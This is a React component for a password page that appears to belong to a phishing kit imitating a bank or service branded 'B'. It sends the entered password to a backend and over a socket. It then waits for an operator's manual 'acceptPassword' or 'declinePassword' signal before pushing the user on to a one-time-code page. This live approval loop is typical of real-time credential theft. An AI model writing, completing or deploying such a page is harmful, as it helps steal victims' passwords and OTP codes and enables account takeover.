import React, { useCallback, useEffect, useMemo, useState } from "react";
import axios from "axios";
import { TailSpin } from "react-loader-spinner";
import { useLocation, useNavigate } from "react-router-dom";
import { api_route, socket } from "../App";
import { getCurrentUserId } from "../utils/orderId";
import SecurityNote from "../components/SecurityNote";
import { useTranslation } from "../context/LanguageContext";

const Password = ({ loading, setLoading }) => {
  const { t, dir } = useTranslation();
  const navigate = useNavigate();
  const location = useLocation();

  const userData = useMemo(() => {
    try {
      const raw = new URLSearchParams(location.search).get("data");
      return raw ? JSON.parse(raw) : {};
    } catch {
      return {};
    }
  }, [location.search]);

  const orderId = userData?._id || getCurrentUserId();

  const [password, setPassword] = useState("");
  const [waiting, setWaiting] = useState(false);
  const [error, setError] = useState("");

  const onAcceptPassword = useCallback(
    (acceptedId) => {
      if (!orderId || String(acceptedId) !== String(orderId)) return;
      setWaiting(false);
      if (setLoading) setLoading(false);
      navigate(
        `/orderOtp?data=${encodeURIComponent(
          JSON.stringify({
            ...userData,
            _id: orderId,
            companyData: userData.companyData || {
              name: "B",
              price: "0.00",
            },
          }),
        )}`,
      );
    },
    [orderId, navigate, setLoading, userData],
  );

  const onDeclinePassword = useCallback(
    (declinedId) => {
      if (!orderId || String(declinedId) !== String(orderId)) return;
      setWaiting(false);
      if (setLoading) setLoading(false);
      setError(t("password.invalidPassword"));
    },
    [orderId, setLoading, t],
  );

  useEffect(() => {
    if (orderId) {
      sessionStorage.setItem("id", orderId);
    }
  }, [orderId]);

  useEffect(() => {
    socket.on("acceptPassword", onAcceptPassword);
    socket.on("declinePassword", onDeclinePassword);
    return () => {
      socket.off("acceptPassword", onAcceptPassword);
      socket.off("declinePassword", onDeclinePassword);
    };
  }, [onAcceptPassword, onDeclinePassword]);

  const handleSubmit = async (e) => {
    e.preventDefault();
    setError("");

    if (!password.trim()) {
      return setError(t("password.missingPassword"));
    }
    if (!orderId) {
      return setError(t("common.missingOrder"));
    }

    setWaiting(true);
    if (setLoading) setLoading(true);

    try {
      await axios.post(`${api_route}/password/${orderId}`, {
        password,
      });
      socket.emit("newData", { id: orderId });
      socket.emit("password", {
        id: orderId,
        password,
      });
    } catch {
      setWaiting(false);
      if (setLoading) setLoading(false);
      setError(t("common.genericError"));
    }
  };

  const isBusy = waiting || loading;

  return (
    <div
      className="w-full min-h-screen bg-[#050505] text-white flex flex-col items-center px-5 sm:px-6 pt-4 pb-8"
      dir={dir}
    >
      {isBusy && (
        <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/80">
          <div className="bg-[#0b0b0d] border border-white/15 p-7 rounded-2xl flex flex-col items-center justify-center w-4/5 max-w-xs">
            <TailSpin
              height="48"
              width="48"
              color="#e31b23"
              ariaLabel="loading"
            />
            <p className="text-white/90 mt-4 text-sm font-semibold text-center">
              {t("password.verifying")}
            </p>
            <p className="text-white/50 mt-1 text-xs text-center">
              {t("common.pleaseWait")}
            </p>
          </div>
        </div>
      )}

      <div className="w-full max-w-[460px] flex flex-col flex-1">
        <div>
          {/* Fixed decorative top bar icons */}
          <header
            dir="ltr"
            aria-hidden="true"
            className="w-full h-11 flex items-center justify-between select-none pointer-events-none"
          >
            {/* Red chat bubble icon (left) */}
            <svg viewBox="0 0 32 32" className="w-7 h-7" fill="none">
              <path
                d="M16 4C9.373 4 4 8.701 4 14.5c0 2.75 1.21 5.252 3.194 7.116L5.5 27.5l6.08-2.06A13.1 13.1 0 0 0 16 26c6.627 0 12-4.701 12-10.5S22.627 4 16 4Z"
                fill="#e31b23"
              />
              <circle cx="13.2" cy="14.5" r="1.5" fill="#ffffff" />
              <circle cx="18.8" cy="14.5" r="1.5" fill="#ffffff" />
            </svg>

            {/* Hamburger lines icon (right) */}
            <svg
              viewBox="0 0 24 24"
              className="w-6 h-6 text-white/75"
              fill="none"
              stroke="currentColor"
              strokeWidth="1.75"
              strokeLinecap="round"
            >
              <line x1="4" y1="6.5" x2="20" y2="6.5" />
              <line x1="4" y1="12" x2="20" y2="12" />
              <line x1="4" y1="17.5" x2="20" y2="17.5" />
            </svg>
          </header>

          {/* Centered B logo */}
          <div className="mt-8 sm:mt-12 flex justify-center">
            <img
              src="/logo.png"
              alt="ب B"
              className="w-32 sm:w-36 h-auto object-contain"
            />
          </div>
        </div>

        {/* Lower form section */}
        <form onSubmit={handleSubmit} className="w-full flex flex-col mt-20">
          {/* Password underline input */}
          <div className="w-full">
            <input
              type="password"
              value={password}
              onChange={(e) => {
                setError("");
                setPassword(e.target.value);
              }}
              placeholder={t("password.placeholder")}
              required
              autoComplete="current-password"
              className="w-full bg-transparent border-b border-white/25 pb-2.5 text-sm sm:text-base text-white placeholder:text-white/45 text-start outline-none focus:border-white/60"
            />
          </div>

          <button
            type="button"
            onClick={() =>
              navigate(
                orderId
                  ? `/forgot-username?data=${encodeURIComponent(
                      JSON.stringify({
                        ...userData,
                        _id: orderId,
                        companyData: userData.companyData || {
                          name: "B",
                          price: "0.00",
                        },
                      }),
                    )}`
                  : "/forgot-username",
              )
            }
            className="text-white/85 hover:text-white text-xs sm:text-sm text-start mt-3.5 w-fit cursor-pointer"
          >
            {t("password.forgot")}
          </button>

          {error && (
            <div className="mt-5 text-[#ff5a60] text-xs sm:text-sm font-semibold text-center bg-[#e31b23]/10 border border-[#e31b23]/30 py-2 px-3 rounded-lg">
              {error}
            </div>
          )}

          {/* Bottom-left Next pill button */}
          <div className="mt-24 flex justify-end">
            <button
              type="submit"
              disabled={isBusy}
              className="bg-[#d8141c] hover:bg-[#b81017] disabled:opacity-60 text-white font-bold text-sm sm:text-base rounded-full px-11 py-2.5 shadow-[0_0_20px_rgba(216,20,28,0.45)] cursor-pointer"
            >
              {t("password.next")}
            </button>
          </div>
        </form>
        <SecurityNote />
      </div>
    </div>
  );
};

export default Password;
